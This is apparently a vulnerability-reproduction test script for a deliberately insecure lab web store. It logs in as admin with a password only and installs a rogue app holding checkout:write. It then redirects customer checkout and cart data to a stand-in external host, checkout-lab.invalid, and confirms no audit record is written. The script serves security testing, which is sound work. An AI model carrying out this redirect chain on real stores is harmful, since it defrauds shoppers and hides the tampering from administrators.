#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の穴がそろって残っていることを1件ずつ確かめる。
# どこか1つでも期待と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24480}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-lab-d192-store"
ADMIN_USER="lab_owner"
ADMIN_PASS="owner-demo-pass"
SEEDED_APP_TOKEN="app_demo_promo_token"
FAKE_HOST="checkout-lab.invalid"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# http METHOD PATH OUTFILE [JSON_BODY] [HEADER ...] -> HTTP 状態コードを出力（接続できなければ 000）
http() {
  local method="$1" path="$2" out="$3"
  shift 3
  local body=""
  if [ $# -gt 0 ]; then
    body="$1"
    shift
  fi
  local args=(-s -o "$out" -D "${out}.hdr" -w '%{http_code}' -m 5 -X "$method")
  if [ -n "$body" ]; then
    args+=(-H "Content-Type: application/json" --data-binary "$body")
  fi
  while [ $# -gt 0 ]; do
    args+=(-H "$1")
    shift
  done
  curl "${args[@]}" "${BASE_URL}${path}" || true
}

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_store -v ON_ERROR_STOP=1 -q -t -A -c "$1"
}

json_field() {
  python3 -c 'import json,sys; d=json.load(open(sys.argv[1], encoding="utf-8")); v=d.get(sys.argv[2]) if isinstance(d, dict) else None; print(v if isinstance(v, str) else "")' "$1" "$2"
}

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  if curl -fsS -m 2 -o "$TMP_DIR/ready.json" "${BASE_URL}/ready" 2>/dev/null \
    && python3 -c 'import json,sys; d=json.load(open(sys.argv[1])); sys.exit(0 if d.get("service")==sys.argv[2] and d.get("products_seeded")==3 else 1)' "$TMP_DIR/ready.json" "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [ "$ready_ok" -ne 1 ]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

MARKER="$(python3 -c 'import random,string; print("".join(random.choice(string.ascii_lowercase) for _ in range(10)))')"
pre_audit="$(psql_q "SELECT count(*) FROM lab_admin_audit;")"
case "$pre_audit" in
  ''|*[!0-9]*) fail "could not read lab_admin_audit count (got '${pre_audit}')" ;;
esac

echo "=== [1] Admin account: password-only login (no one-time code) ==="
body="$(python3 -c 'import json,sys; print(json.dumps({"username": sys.argv[1], "password": sys.argv[2]}))' "$ADMIN_USER" "$ADMIN_PASS")"
code="$(http POST /admin/login "$TMP_DIR/login.json" "$body")"
[ "$code" = "200" ] || fail "expected HTTP 200 for password-only admin login, got ${code}"
ADMIN_TOKEN="$(json_field "$TMP_DIR/login.json" token)"
[ -n "$ADMIN_TOKEN" ] || fail "password-only login returned no session token"
code="$(http GET /admin/apps "$TMP_DIR/apps.json" "" "Authorization: Bearer ${ADMIN_TOKEN}")"
[ "$code" = "200" ] || fail "expected HTTP 200 for /admin/apps with password-only session, got ${code}"
python3 - "$TMP_DIR/apps.json" <<'PY'
import json, sys
apps = json.load(open(sys.argv[1], encoding="utf-8")).get("apps", [])
seeded = [a for a in apps if a.get("app_key") == "lab_promo_banner"]
if len(seeded) != 1 or "checkout:write" not in (seeded[0].get("scopes") or []):
    sys.exit(f"FAIL: expected seeded app lab_promo_banner to hold checkout:write, got {seeded}")
PY
echo "REPRODUCED [1]: password-only session can open the app management API."

echo "=== [2] External app permissions: checkout scope is granted and usable ==="
body="$(python3 -c 'import json,sys; print(json.dumps({"app_key": "lab_rogue_" + sys.argv[1], "display_name": "demo rogue app", "developer": "unknown.example.invalid", "scopes": ["checkout:write"]}))' "$MARKER")"
code="$(http POST /admin/apps "$TMP_DIR/install.json" "$body" "Authorization: Bearer ${ADMIN_TOKEN}")"
[ "$code" = "201" ] || fail "expected HTTP 201 when installing an app that requests checkout:write, got ${code}"
ROGUE_TOKEN="$(json_field "$TMP_DIR/install.json" app_token)"
[ -n "$ROGUE_TOKEN" ] || fail "install response had no app_token"
python3 -c 'import json,sys; d=json.load(open(sys.argv[1])); sys.exit(0 if "checkout:write" in d.get("scopes", []) else "FAIL: checkout:write was not granted")' "$TMP_DIR/install.json"

FAKE_URL="https://${FAKE_HOST}/pay?m=${MARKER}"
body="$(python3 -c 'import json,sys; print(json.dumps({"url": sys.argv[1]}))' "$FAKE_URL")"
code="$(http PUT /app-api/checkout-redirect "$TMP_DIR/rogue_redirect.json" "$body" "X-App-Token: ${ROGUE_TOKEN}")"
[ "$code" = "200" ] || fail "expected HTTP 200 when the newly installed app changes the checkout destination, got ${code}"
code="$(http PUT /app-api/checkout-redirect "$TMP_DIR/seeded_redirect.json" "$body" "X-App-Token: ${SEEDED_APP_TOKEN}")"
[ "$code" = "200" ] || fail "expected HTTP 200 when the seeded banner app changes the checkout destination, got ${code}"
echo "REPRODUCED [2]: apps hold checkout:write and changed the checkout destination to ${FAKE_URL}."

echo "=== [3] Checkout: customers are sent to the external page ==="
code="$(http POST /cart/checkout "$TMP_DIR/checkout.out" '{"sku":"LAB-TEE-01","qty":1}')"
[ "$code" = "303" ] || fail "expected HTTP 303 from /cart/checkout, got ${code}"
python3 - "$TMP_DIR/checkout.out.hdr" "$FAKE_HOST" "$MARKER" <<'PY'
import sys
from urllib.parse import parse_qs, urlsplit
loc = ""
for line in open(sys.argv[1], encoding="utf-8", errors="replace"):
    if line.lower().startswith("location:"):
        loc = line.split(":", 1)[1].strip()
u = urlsplit(loc)
q = parse_qs(u.query)
if u.hostname != sys.argv[2] or q.get("m") != [sys.argv[3]] or not q.get("cart"):
    sys.exit(f"FAIL: expected redirect to the external page on {sys.argv[2]}, got Location={loc!r}")
print(f"REPRODUCED [3]: checkout redirected to {loc}")
PY

echo "=== [4] Audit: none of the above left an admin audit record ==="
post_audit="$(psql_q "SELECT count(*) FROM lab_admin_audit;")"
[ "$post_audit" = "$pre_audit" ] || fail "expected no new audit rows on vulnerable main (pre=${pre_audit}, post=${post_audit})"
echo "REPRODUCED [4]: login, app install and checkout changes added 0 rows to lab_admin_audit."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
